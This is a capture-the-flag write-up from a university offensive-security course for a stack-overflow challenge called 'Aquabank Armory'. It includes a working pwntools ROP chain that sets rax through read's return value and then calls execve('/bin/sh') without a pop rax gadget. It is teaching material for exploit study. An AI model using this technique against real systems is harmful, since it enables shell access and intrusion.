# Aquabank Armory

**Category:** pwn / syscall ROP — execve with no `pop rax` gadget · **Course:** Offensive Security (PoliTo)

## Challenge

A recap-style syscall ROP: the binary ships only `pop rdi/rsi/rdx; ret` and `syscall; ret` gadgets (no `pop rax`), overflows a 64-byte stack buffer, and gives no `win`, no `/bin/sh` string, and no libc leak. The shell has to be built from a raw `execve` syscall.

## Vulnerability

64-byte buffer, `read(..., 512)`, no canary. The real puzzle is reaching `execve` (`rax = 59`) when there's no gadget to set `rax` directly.

## Exploitation

The key trick: **`read` returns the number of bytes read in `rax`.** Reading exactly 59 bytes leaves `rax = 59`, which is the `execve` syscall number — so no `pop rax` is needed.

1. ROP a call to `read(0, bss, 59)` — this both writes `"/bin/sh\0"` into the writable `.bss` and leaves `rax = 59` afterwards.
2. Set `rdi = bss` (`"/bin/sh"`), `rsi = 0`, `rdx = 0`, then hit `syscall; ret` → `execve("/bin/sh", NULL, NULL)`.

As in `solve.py`:

```python
offset = 72
bss    = elf.bss()

payload = flat(
    b"A" * offset,
    # read(0, bss, 59)  -> writes "/bin/sh" and leaves rax = 59 (execve)
    p64(elf.sym.pop_rdi_ret), p64(0),
    p64(elf.sym.pop_rsi_ret), p64(bss),
    p64(elf.sym.pop_rdx_ret), p64(59),
    p64(elf.sym.read),
    # execve(bss, 0, 0)  with rax = 59 carried over from read
    p64(elf.sym.pop_rdi_ret), p64(bss),
    p64(elf.sym.pop_rsi_ret), p64(0),
    p64(elf.sym.pop_rdx_ret), p64(0),
    p64(elf.sym.syscall_ret),
)
p.send(payload)
p.send(b"/bin/sh\x00" + b"A" * (59 - len("/bin/sh\x00")))   # exactly 59 bytes
```

## Files

- `main.c` — challenge source
- `aquabank-armory` — compiled challenge binary
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
